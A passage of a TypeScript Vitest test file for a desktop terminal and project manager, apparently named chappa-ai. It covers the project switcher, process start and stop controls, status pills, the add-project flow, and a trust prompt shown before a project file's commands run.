    restartWorkspaceCommand: vi.fn(async () => 900),
    listAgentTools: vi.fn(async () => ({ tools: [], machine_mode_types: ["claude", "opencode"] as const })),
    upsertAgentTool: vi.fn(async (t) => t),
    deleteAgentTool: vi.fn(async () => {}),
    parseAgentCommand: vi.fn(async () => ({ tool: emptyAgentTool(), docker_detected: false, warnings: [] })),
    spawnAgent: vi.fn(async (req: ipc.SpawnAgentRequestDto) => fakeSpawnResponse(800 + next++, req)),
    sendAgentInput: vi.fn(async () => ({ delivered: true, waited_ms: 0, seq_before: 0 })),
    getAgentEvents: vi.fn(async () => []),
    listRecords: vi.fn(async () => []),
    getRecordRuns: vi.fn(async () => []),
    startRecord: vi.fn(async (recordId: string) => ({ record_id: recordId, kind: "terminal" as const, term_id: null, run_uuid: null, pending: false })),
    resumeRecord: vi.fn(async (recordId: string) => ({
      record_id: recordId,
      kind: "agent" as const,
      term_id: 1,
      run_uuid: "run-resume",
      session_id: "s",
      check: "quiet" as const,
    })),
    removeRecord: vi.fn(async (recordId: string) => ({ record_id: recordId, kind: "agent" as const, removed: true, runs_deleted: 0 })),
    updateAgentRecord: vi.fn(async (recordId: string): Promise<ipc.RecordDto> => ({ record_id: recordId, kind: "agent", name: "", project_id: null, status: "stopped", term_id: null, last_run: null })),
  };
  return { api, calls };
}

function click(el: Element): void {
  el.dispatchEvent(new MouseEvent("mousedown", { bubbles: true, cancelable: true }));
  el.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));
}

function projectRows(root: HTMLElement): NodeListOf<Element> {
  return root.querySelectorAll(".chappa-process-row");
}

function rowButton(row: Element, title: string): HTMLButtonElement {
  return [...row.querySelectorAll<HTMLButtonElement>(".chappa-process-btn")].find(
    (b) => b.title === title,
  )!;
}

describe("App projects", () => {
  it("mounts a switcher fed by list_projects", async () => {
    const { api } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    expect(api.listProjects).toHaveBeenCalledTimes(1);
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("Project…");
    panelDispose(app);
  });

  it("the switcher opens via mousedown→click and a project option opens it", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();

    // mousedown → click on the switcher button: the menu (with one project
    // option + the add affordance) appears.
    const switcher = root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!;
    expect((root.querySelector(".chappa-project-menu") as HTMLElement).style.display).toBe("none");
    click(switcher);
    const menu = root.querySelector<HTMLElement>(".chappa-project-menu")!;
    expect(menu.style.display).toBe("block");
    const options = root.querySelectorAll(".chappa-project-option");
    expect(options.length).toBe(1);
    expect(options[0].querySelector(".chappa-project-option-name")?.textContent).toBe("chappa-ai");
    // The option wears the project badge before its name.
    expect(options[0].querySelector(".chappa-project-badge")?.textContent).toBe("CA");

    // mousedown → click on the option: open_project runs and process rows land.
    click(options[0]);
    await FLUSH();
    expect(calls.openProject).toEqual([1]);
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("chappa-ai");
    expect(projectRows(root).length).toBe(2);
    expect(root.querySelector(".chappa-project-name")?.textContent).toBe("chappa-ai");
    panelDispose(app);
  });

  it("renders process rows with AUTO/YML badges, command, and the status pill", async () => {
    const { api } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    const rows = projectRows(root);
    expect(rows.length).toBe(2);
    const first = rows[0];
    expect(first.querySelector(".chappa-process-name")?.textContent).toBe("import + summarize on open");
    expect(first.querySelector(".chappa-process-cmd")?.textContent).toBe("py app/summarize.py");
    // AUTO badge only on auto_start; no YML badge — the project file is
    // unconditional, so there is nothing for a badge to distinguish.
    expect(first.querySelector(".chappa-process-badge.auto")).not.toBeNull();
    expect(rows[1].querySelector(".chappa-process-badge.auto")).toBeNull();
    expect(first.querySelectorAll(".chappa-process-badge").length).toBe(1);
    // The project is trusted, so the auto_start process already started
    // (pill: starting); the non-auto process stays stopped.
    expect(first.querySelector(".chappa-status-pill")?.textContent).toBe("starting");
    expect(rows[1].querySelector(".chappa-status-pill")?.textContent).toBe("stopped");
    panelDispose(app);
  });

  it("the Edit pane has NO sync switch and always shows the project-file row", async () => {
    const { api } = projectApi({
      projects: [{ id: 1, name: "bare", path: "/p/bare", icon: null, notificationLevel: null }],
    });
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    // AUTO badge on the auto_start command; the YML badge (which used to
    // distinguish Synced from native-only) is gone — every project is now
    // file-backed.
    const first = projectRows(root)[0];
    expect(first.querySelector(".chappa-process-badge.auto")).not.toBeNull();
    expect(first.querySelectorAll(".chappa-process-badge").length).toBe(1);

    // The Edit pane: no sync toggle (removed it) and the
    // project-file row (chappa.yml) is unconditional, with its load-state chip.
    app.openEditPane(1);
    expect(app.editPaneElement!.querySelector('[data-setting="configSync"]')).toBeNull();
    const paneText = app.editPaneElement!.textContent!;
    expect(paneText).toContain("CHAPPA.YML");
    expect(paneText).toContain("chappa.yml");
    panelDispose(app);
  });

  it("trust gate: Skip confirms and starts nothing", async () => {
    const { api, calls } = projectApi({
      openResult: {
        project: { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
        trustPending: true,
        trustPrompt: promptOf(["py app/summarize.py"]),
        trustHash: "h",
        processes: [
          { name: "s", command: "py app/summarize.py", status: "stopped", autoStart: true, autoRestart: false, restartWhenChanged: [], termId: null, exitCode: null, notificationLevel: null, workingDir: null, env: {}, favorite: false, disableAutoRename: false },
        ],
      },
    });
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    expect(calls.confirmTrust).toEqual([[1, false]]);
    expect(calls.startProcess).toEqual([]);
    panelDispose(app);
  });

  it("trust gate: an EMPTY command list is trusted silently, no dialog", async () => {
    // A dialog asking to run nothing is noise (found on the host:
    // adding a project with a bare chappa.yml popped an empty Run/Cancel).
    const shown: string[][] = [];
    const { api, calls } = projectApi({
      openResult: {
        project: { id: 1, name: "bare", path: "/p/bare", icon: null, notificationLevel: null },
        trustPending: true,
        trustPrompt: null,
        trustHash: "h",
        processes: [],
      },
    });
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async (commands) => {
        shown.push(shellLines(commands));
        return true;
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    expect(shown).toEqual([]); // never asked
    expect(calls.confirmTrust).toEqual([[1, true]]); // hash recorded anyway
    expect(calls.startProcess).toEqual([]);
    panelDispose(app);
  });

  it("trust gate: Run lists the auto-start commands, records the hash, and starts them", async () => {
    const shown: string[][] = [];
    const { api, calls } = projectApi({
      openResult: {
        project: { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
        trustPending: true,
        trustPrompt: promptOf(["py app/summarize.py", "py app/design_sync.py"]),
        trustHash: "h",
        processes: [
          { name: "import + summarize on open", command: "py app/summarize.py", status: "stopped", autoStart: true, autoRestart: false, restartWhenChanged: [], termId: null, exitCode: null, notificationLevel: null, workingDir: null, env: {}, favorite: false, disableAutoRename: false },
          { name: "chappa-ai tui", command: "py app/tui.py", status: "stopped", autoStart: false, autoRestart: false, restartWhenChanged: [], termId: null, exitCode: null, notificationLevel: null, workingDir: null, env: {}, favorite: false, disableAutoRename: false },
        ],
      },
    });
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async (commands) => {
        shown.push(shellLines(commands));
        return true;
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    // The confirm listed exactly the auto-start commands.
    expect(shown).toEqual([["py app/summarize.py", "py app/design_sync.py"]]);
    expect(calls.confirmTrust).toEqual([[1, true]]);
    // Run trusts the content the prompt was built from, by its hash.
    expect(api.confirmProjectTrust).toHaveBeenCalledWith(1, true, "h");
    // Only the auto_start process spawned (chappa-ai tui is not auto_start).
    expect(calls.startProcess).toEqual([[1, "import + summarize on open"]]);
    panelDispose(app);
  });

  it("trust gate: Run starts nothing when the file changed under the prompt", async () => {
    const { api, calls } = projectApi({
      openResult: {
        project: { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
        trustPending: true,
        trustPrompt: promptOf(["py app/summarize.py"]),
        trustHash: "h",
        processes: [
          { name: "s", command: "py app/summarize.py", status: "stopped", autoStart: true, autoRestart: false, restartWhenChanged: [], termId: null, exitCode: null, notificationLevel: null, workingDir: null, env: {}, favorite: false, disableAutoRename: false },
        ],
      },
    });
    // Rust refuses: the hash the prompt showed is no longer the file's.
    api.confirmProjectTrust = vi.fn(async () => {
      throw new Error("chappa.yml changed after the prompt was shown; nothing was trusted");
    });
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => true });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    expect(calls.startProcess).toEqual([]);
    panelDispose(app);
  });

  it("a start refused for untrusted content asks the trust prompt, and starts once the person chose Run", async () => {
    const { api, calls } = projectApi();
    let trusted = false;
    const started: string[] = [];
    api.startProjectProcess = vi.fn(async (_id: number, name: string) => {
      if (!trusted) throw new Error(`not trusted: \`${name}\` is defined by this project's chappa.yml`);
      started.push(name);
      return 77;
    });
    api.projectTrustPrompt = vi.fn(async () => ({ hash: "h-loaded", prompt: promptOf(["every command"]) }));
    api.confirmProjectTrust = vi.fn(async (id: number, run: boolean, hash?: string) => {
      calls.confirmTrust.push([id, run]);
      expect(hash).toBe("h-loaded");
      trusted = run;
    });
    const asked: string[][] = [];
    let answer = false;
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async (commands) => {
        asked.push(shellLines(commands));
        return answer;
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    const first = projectRows(root)[0];
    asked.length = 0;
    calls.confirmTrust.length = 0;
    // Skip: nothing is trusted and nothing starts.
    click(rowButton(first, "Start"));
    await FLUSH();
    expect(asked).toEqual([["every command"]]);
    expect(calls.confirmTrust).toEqual([]);
    expect(started).toEqual([]);
    // Run: the shown content is trusted (by the hash it was built from) and
    // the start goes through.
    answer = true;
    click(rowButton(first, "Start"));
    await FLUSH();
    await FLUSH();
    expect(calls.confirmTrust).toEqual([[1, true]]);
    expect(started).toEqual(["import + summarize on open"]);
    panelDispose(app);
  });

  it("process-row Start/Stop/Restart buttons work via mousedown→click", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    const rows = projectRows(root);
    const first = rows[0];

    // Start (disabled while stopped? no — start is enabled when stopped).
    click(rowButton(first, "Start"));
    await FLUSH();
    expect(calls.startProcess).toEqual([[1, "import + summarize on open"]]);
    // The process is now live: the pill says starting and Stop is enabled.
    expect(first.querySelector(".chappa-status-pill")?.textContent).toBe("starting");
    expect((rowButton(first, "Stop") as HTMLButtonElement).disabled).toBe(false);

    // Stop: the lifecycle command runs and the row returns to stopped.
    click(rowButton(first, "Stop"));
    await FLUSH();
    expect(calls.stopProcess).toEqual([[1, "import + summarize on open"]]);
    expect(first.querySelector(".chappa-status-pill")?.textContent).toBe("stopped");

    // Restart: stop-then-start.
    click(rowButton(first, "Restart"));
    await FLUSH();
    expect(calls.stopProcess).toEqual([
      [1, "import + summarize on open"],
      [1, "import + summarize on open"],
    ]);
    expect(calls.startProcess.length).toBe(2);
    panelDispose(app);
  });

  it("a command stopping cleanly reads Stopping… until the stop is over, and its Stop is Force stop meanwhile", async () => {
    const { api, calls } = projectApi();
    const forced: boolean[] = [];
    api.stopProjectProcess = vi.fn(async (id: number, name: string, force?: boolean) => {
      calls.stopProcess.push([id, name]);
      forced.push(force === true);
      return { stopping: true };
    });
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    const name = "import + summarize on open";
    const first = projectRows(root)[0];
    const pill = (): string | null | undefined => first.querySelector(".chappa-status-pill")?.textContent;
    const appAny = app as unknown as { applyProcessStatus: (p: ipc.ProjectProcessStatusEvent) => void };

    click(rowButton(first, "Start"));
    await FLUSH();
    appAny.applyProcessStatus({ project_id: 1, name, status: "running", exit_code: null, term_id: 42 });
    click(rowButton(first, "Stop"));
    await FLUSH();
    // Accepted, not over: the row is not stopped yet.
    expect(pill()).toBe("Stopping…");
    const force = rowButton(first, "Force stop");
    expect(force.disabled).toBe(false);
    expect(rowButton(first, "Start").disabled).toBe(true);

    // A second press of the same button is Force stop.
    click(force);
    await FLUSH();
    expect(forced).toEqual([false, true]);
    expect(pill()).toBe("Stopping…");

    // The stop is over once nothing is left: stopped, and Stop is Stop again.
    appAny.applyProcessStatus({ project_id: 1, name, status: "stopped", exit_code: null, term_id: null, stopping: false });
    expect(pill()).toBe("stopped");
    expect(rowButton(first, "Stop").disabled).toBe(true);
    expect(rowButton(first, "Start").disabled).toBe(false);
    panelDispose(app);
  });

  it("re-Start after a natural exit spawns fresh (dead panel must not eat the start)", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    const first = projectRows(root)[0];
    click(rowButton(first, "Start"));
    await FLUSH();
    expect(calls.startProcess.length).toBe(1);

    // The child runs and exits cleanly. The panel is kept (scrollback), but
    // its terminal id and frames channel are spent.
    const appAny = app as unknown as { applyProcessStatus: (p: ipc.ProjectProcessStatusEvent) => void };
    appAny.applyProcessStatus({ project_id: 1, name: "import + summarize on open", status: "running", exit_code: null, term_id: 42 });
    appAny.applyProcessStatus({ project_id: 1, name: "import + summarize on open", status: "exited", exit_code: 0, term_id: 42 });
    expect(first.querySelector(".chappa-status-pill")?.textContent).toBe("exited");

    // Start again via the full event sequence. panel.start() is idempotent,
    // so a retained dead panel would return its old id and the spawn would
    // never reach Rust (the stuck-on-"starting" regression). The re-start
    // MUST hit the api a second time — from a fresh panel.
    click(rowButton(first, "Start"));
    await FLUSH();
    expect(calls.startProcess.length).toBe(2);
    expect(first.querySelector(".chappa-status-pill")?.textContent).toBe("starting");
    panelDispose(app);
  });

  it("clicking a process card focuses its panel via mousedown→click (the way back)", async () => {
    const { api } = projectApi();
    const root = document.createElement("div");
    // Attached: the refocus assertion needs real jsdom focus, which is a
    // no-op on detached subtrees.
    document.body.appendChild(root);
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    const rows = projectRows(root);
    click(rowButton(rows[0], "Start"));
    await FLUSH();
    click(rowButton(rows[1], "Start"));
    await FLUSH();
    // Each start auto-activates its panel — the SECOND row holds the marker.
    expect(rows[1].classList.contains("active")).toBe(true);
    expect(rows[0].classList.contains("active")).toBe(false);

    // mousedown → click on the first card's info area: the way back to a
    // panel after switching away (there was none).
    click(rows[0].querySelector(".chappa-process-info")!);
    expect(rows[0].classList.contains("active")).toBe(true);
    expect(rows[1].classList.contains("active")).toBe(false);

    // The row element ITSELF is clickable too — padding and the gaps around
    // the info column must not be dead zones (follow-up).
    click(rows[1]);
    expect(rows[1].classList.contains("active")).toBe(true);
    expect(rows[0].classList.contains("active")).toBe(false);

    // The status pill (side column, not a button) also focuses.
    click(rows[0].querySelector(".chappa-status-pill")!);
    expect(rows[0].classList.contains("active")).toBe(true);

    // Re-clicking the ALREADY-active card gives the terminal's textarea
    // keyboard focus back (the click itself steals DOM focus; without the
    // refocus the pane looks focused but eats no keys — regression).
    (document.activeElement as HTMLElement | null)?.blur?.();
    click(rows[0]);
    const ta = root.querySelector<HTMLTextAreaElement>(".chappa-panel-host.active .chappa-textarea");
    expect(document.activeElement).toBe(ta);

    // Activation ORDER contract: the host must be visible BEFORE
    // setActive(true) runs, because setActive focuses the textarea and
    // focus() inside display:none silently does nothing in a real browser
    // (jsdom focus ignores CSS, so we lock the call order instead).
    const entries = (app as unknown as { entries: Map<number, { panel: { setActive(a: boolean): void }; host: HTMLElement }> }).entries;
    const hidden = [...entries.entries()].find(([id]) => id !== (app as unknown as { activeId: number }).activeId)!;
    const [hiddenId, hiddenEntry] = hidden;
    let hostVisibleAtSetActive: boolean | null = null;
    const origSetActive = hiddenEntry.panel.setActive.bind(hiddenEntry.panel);
    hiddenEntry.panel.setActive = (a: boolean) => {
      if (a) hostVisibleAtSetActive = hiddenEntry.host.classList.contains("active");
      origSetActive(a);
    };
    app.activate(hiddenId);
    expect(hostVisibleAtSetActive).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("clicking a stopped command fronts its record card, and its ▶ Start spawns", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    const rows = projectRows(root);
    // Run the first command so the stack has a real panel showing.
    click(rowButton(rows[0], "Start"));
    await FLUSH();
    const started = root.querySelectorAll(".chappa-panel-host:not(.chappa-record-pane)");

    // mousedown → click the SECOND (never-started) card: the stopped-command
    // pane fronts instead of the stack staying on command one.
    click(rows[1]);
    const empty = root.querySelector<HTMLElement>(".chappa-record-pane")!;
    expect(empty.classList.contains("active")).toBe(true);
    expect(empty.querySelector(".chappa-record-title")?.textContent).toBe("chappa-ai tui is stopped");
    expect(empty.querySelector(".chappa-record-hint")?.textContent).toBe("Start it to run this process.");
    expect(rows[1].classList.contains("active")).toBe(true);
    // Every real panel deactivated.
    for (const host of started) expect(host.classList.contains("active")).toBe(false);

    // ▶ Start from the pane spawns THAT command; the empty state hides when
    // its panel activates.
    click(empty.querySelector(".chappa-record-action")!);
    await FLUSH();
    expect(calls.startProcess.length).toBe(2);
    expect(calls.startProcess[1][1]).not.toBe(calls.startProcess[0][1]);
    expect(empty.classList.contains("active")).toBe(false);

    // Stop on the FOCUSED command lands on its own stopped pane.
    click(rowButton(rows[1], "Stop"));
    await FLUSH();
    expect(empty.classList.contains("active")).toBe(true);
    expect(rows[1].classList.contains("active")).toBe(true);
    panelDispose(app);
  });

  it("a started process panel is NOT a rail row (it lives in the project section)", async () => {
    const { api } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.newShell(); // blank start: the mount shell
    await app.openProject(1);
    await FLUSH();
    click(rowButton(projectRows(root)[0], "Start"));
    await FLUSH();
    // The mount shell is the only rail row; the process panel is not.
    expect(root.querySelectorAll(".chappa-rail-item").length).toBe(1);
    expect(projectRows(root).length).toBe(2);
    panelDispose(app);
  });

  it("project://process_status drives the row pill in place", async () => {
    const { api } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    const row = projectRows(root)[0];
    const appAny = app as unknown as { applyProcessStatus: (p: ipc.ProjectProcessStatusEvent) => void };

    appAny.applyProcessStatus({ project_id: 1, name: "import + summarize on open", status: "running", exit_code: null, term_id: 42 });
    expect(row.querySelector(".chappa-status-pill")?.textContent).toBe("running");
    expect(row.querySelector(".chappa-status-pill")?.classList.contains("running")).toBe(true);

    // Failed exit flips the pill red.
    appAny.applyProcessStatus({ project_id: 1, name: "import + summarize on open", status: "failed", exit_code: 2, term_id: 42 });
    expect(row.querySelector(".chappa-status-pill")?.textContent).toBe("failed");
    expect(row.querySelector(".chappa-status-pill")?.classList.contains("failed")).toBe(true);
    panelDispose(app);
  });

  it("project://start_requested (control surface) takes the rail-click start path", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    const appAny = app as unknown as { applyStartRequested: (p: ipc.ProjectStartRequestedEvent) => void };

    appAny.applyStartRequested({ project_id: 1, name: "import + summarize on open" });
    await FLUSH();
    expect(calls.startProcess).toEqual([[1, "import + summarize on open"]]);

    // Idempotent on a live row: the second request is the click guard's no-op.
    appAny.applyStartRequested({ project_id: 1, name: "import + summarize on open" });
    await FLUSH();
    expect(calls.startProcess.length).toBe(1);

    // Unknown project / process: ignored, never a throw or a spawn.
    appAny.applyStartRequested({ project_id: 99, name: "import + summarize on open" });
    appAny.applyStartRequested({ project_id: 1, name: "no such process" });
    await FLUSH();
    expect(calls.startProcess.length).toBe(1);
    panelDispose(app);
  });

  it("S/A/P chords act on the project (and the terminal never sees them)", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    const key = (k: string): void => {
      window.dispatchEvent(
        new KeyboardEvent("keydown", { key: k, ctrlKey: true, shiftKey: true, bubbles: true, cancelable: true }),
      );
    };
    // S = start auto-starting (only the auto_start process).
    key("s");
    await FLUSH();
    expect(calls.startProcess).toEqual([[1, "import + summarize on open"]]);

    // A = start all (the other process now too).
    key("a");
    await FLUSH();
    expect(calls.startProcess.length).toBe(2);

    // P = stop all.
    key("p");
    await FLUSH();
    expect(calls.stopProcess).toEqual([
      [1, "import + summarize on open"],
      [1, "chappa-ai tui"],
    ]);
    panelDispose(app);
  });

  it("the header S/A/P buttons perform the same actions via mousedown→click", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    await FLUSH();

    const headerBtn = (label: string): HTMLButtonElement =>
      [...root.querySelectorAll<HTMLButtonElement>(".chappa-project-action")].find((b) => b.textContent === label)!;
    click(headerBtn("S"));
    await FLUSH();
    expect(calls.startProcess).toEqual([[1, "import + summarize on open"]]);
    click(headerBtn("A"));
    await FLUSH();
    expect(calls.startProcess.length).toBe(2);
    click(headerBtn("P"));
    await FLUSH();
    expect(calls.stopProcess.length).toBe(2);
    panelDispose(app);
  });

  it("Add project prompts for a path + name and opens the new project", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      promptAddProject: async () => ({ path: "/p/new", name: "new one" }),
    });
    await app.mount();
    // Open the switcher and mousedown→click the add affordance.
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    click(root.querySelector<HTMLButtonElement>(".chappa-project-add")!);
    await FLUSH();
    expect(calls.addProject).toEqual([["/p/new", "new one"]]);
    expect(calls.openProject).toEqual([2]);
    // The menu closed after the add.
    expect((root.querySelector(".chappa-project-menu") as HTMLElement).style.display).toBe("none");
    panelDispose(app);
  });

  it("adding a folder whose chappa.yml is the workspace file says so and offers the rename", async () => {
    const { api, calls } = projectApi();
    const clash =
      "this folder's chappa.yml is the linked workspace file (/p/team/chappa.yml); rename the workspace file to chappa.workspace.yml";
    const added = vi.mocked(api.addProject).getMockImplementation()!;
    vi.mocked(api.addProject)
      .mockImplementationOnce(async () => {
        throw clash;
      })
      .mockImplementationOnce(async () => {
        throw clash;
      })
      .mockImplementation(added);
    const offers: string[] = [];
    const errors: string[] = [];
    let accept = false;
    const renamed = vi.fn(async () => ({
      setting: "/p/team/chappa.workspace.yml",
      path: "/p/team/chappa.workspace.yml",
      name: null,
      error: null,
      trusted: false,
      trustHash: "h",
      prompt: null,
      clashes: [],
    }));
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      promptAddProject: async () => ({ path: "/p/team", name: null }),
      confirmWorkspaceRename: async (message) => {
        offers.push(message);
        return accept;
      },
      renameWorkspaceFile: renamed,
      showError: async (message) => void errors.push(message),
    });
    await app.mount();
    // Declined: nothing is renamed, nothing is added, no second error box.
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    click(root.querySelector<HTMLButtonElement>(".chappa-project-add")!);
    await FLUSH();
    expect(offers).toHaveLength(1);
    expect(offers[0]).toContain("is the linked workspace file");
    expect(offers[0]).toContain("Rename the workspace file chappa.yml in /p/team to chappa.workspace.yml?");
    expect(renamed).not.toHaveBeenCalled();
    expect(calls.openProject).toEqual([]);
    expect(errors).toEqual([]);
    // Accepted: the add is refused once more, the workspace file is renamed,
    // then the folder is added and opened.
    accept = true;
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    click(root.querySelector<HTMLButtonElement>(".chappa-project-add")!);
    await FLUSH();
    await FLUSH();
    expect(offers).toHaveLength(2);
    expect(renamed).toHaveBeenCalledTimes(1);
    expect(calls.addProject).toEqual([["/p/team", null]]);
    expect(calls.openProject).toEqual([2]);
    expect(errors).toEqual([]);
    panelDispose(app);
  });

  it("adds a folder without chappa.yml directly — no init offer", async () => {
    // add_project accepts a bare directory (no project file, no
    // chappa.yml), gains a file only once a command is added.
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      promptAddProject: async () => ({ path: "C:\\p\\fresh dir", name: null }),
    });
    await app.mount();
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    click(root.querySelector<HTMLButtonElement>(".chappa-project-add")!);
    await FLUSH();
    // No init round trip; the bare directory registered and opened, and the
    // add-failure surface was never armed.
    expect(calls.addProject).toEqual([["C:\\p\\fresh dir", null]]);
    expect(calls.openProject).toEqual([2]);
    panelDispose(app);
  });

  it("an add failure surfaces a reason (project registration refused)", async () => {
    const shown: string[] = [];
    const { api, calls } = projectApi();
    api.addProject = vi.fn(async () => {
      throw new Error("projects.json is read-only");
    });
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      promptAddProject: async () => ({ path: "/p/fresh", name: null }),
      showError: async (m) => {
        shown.push(m);
      },
    });
    await app.mount();
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    click(root.querySelector<HTMLButtonElement>(".chappa-project-add")!);
    await FLUSH();
    // A registration refusal surfaces through showError (it used to be a bare
    // console.error — "nothing happened") rather than a dead init retry.
    expect(shown.length).toBe(1);
    expect(shown[0]).toContain("projects.json is read-only");
    expect(calls.openProject).toEqual([]);
    panelDispose(app);
  });

  it("switching projects keeps the previous one's processes running", async () => {
    // REWRITTEN when the semantics flipped: "opening a
    // project no longer closes the previous one … Switching =
    // expand/collapse, nothing stops."
    const { api, calls } = projectApi({
      projects: [
        { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
        { id: 2, name: "other", path: "/p/other", icon: null, notificationLevel: null },
      ],
    });
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await app.openProject(1);
    click(rowButton(projectRows(root)[0], "Start"));
    await FLUSH();
    expect(calls.startProcess).toEqual([[1, "import + summarize on open"]]);

    // Switch to project 2: NO stop of project 1's process (auto-start of
    // project 2's trusted commands is the only new lifecycle traffic).
    await app.openProject(2);
    await FLUSH();
    expect(calls.stopProcess).toEqual([]);
    // Project 2's rows now show; project 1 collapsed to a one-line summary.
    expect(projectRows(root).length).toBe(2);
    const summary = root.querySelector(".chappa-project-summary")!;
    expect(summary.querySelector(".chappa-project-summary-name")?.textContent).toBe("chappa-ai");
    expect(summary.querySelector(".chappa-project-pill")?.textContent).toBe("1/2");
    panelDispose(app);
  });

  it("overlapping opens of the same project reach Rust exactly once", async () => {
    // The `openProjects.has` guard runs before the first await, so two
    // overlapping opens both used to reach `open_project` — whose
    // reset-idempotency would tear down the first call's fresh runtime.
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    const first = app.openProject(1);
    const second = app.openProject(1); // synchronous with the first
    await Promise.all([first, second]);
    await FLUSH();
    expect(calls.openProject).toEqual([1]);
    // The one open landed fully: rows rendered, switcher named.
    expect(projectRows(root).length).toBe(2);
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("chappa-ai");
    panelDispose(app);
  });
});

// --- add-project modal + rename ------------------------------------

describe("App add-project flow", () => {
  const LAST_DIR_KEY = "chappa-ai.lastProjectDir";
  const field = (cls: string): HTMLInputElement =>
    document.querySelector<HTMLInputElement>(cls)!;
  const dialogButton = (cls: string): HTMLButtonElement | null =>
    document.querySelector<HTMLButtonElement>(cls);
  const type = (el: HTMLInputElement, value: string): void => {
    el.value = value;
    el.dispatchEvent(new Event("input", { bubbles: true }));
  };
  /** Open the switcher and press "＋ Add project…". */
  const openAddModal = (root: HTMLElement): void => {
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    click(root.querySelector<HTMLButtonElement>(".chappa-project-add")!);
  };

  beforeEach(() => {
    // The remembered dir is real localStorage; keep tests independent.
    try {
      window.localStorage.removeItem(LAST_DIR_KEY);
    } catch {
      /* no storage in this environment: the app degrades, so does the test */
    }
  });

  it("browse fills the path, the name auto-fills, a user edit sticks, Add sends both", async () => {
    const { api, calls } = projectApi({ picked: "/workspace/code/chappa-ai" });
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      canBrowseDirectories: true,
    });
    await app.mount();
    openAddModal(root);
    await FLUSH();

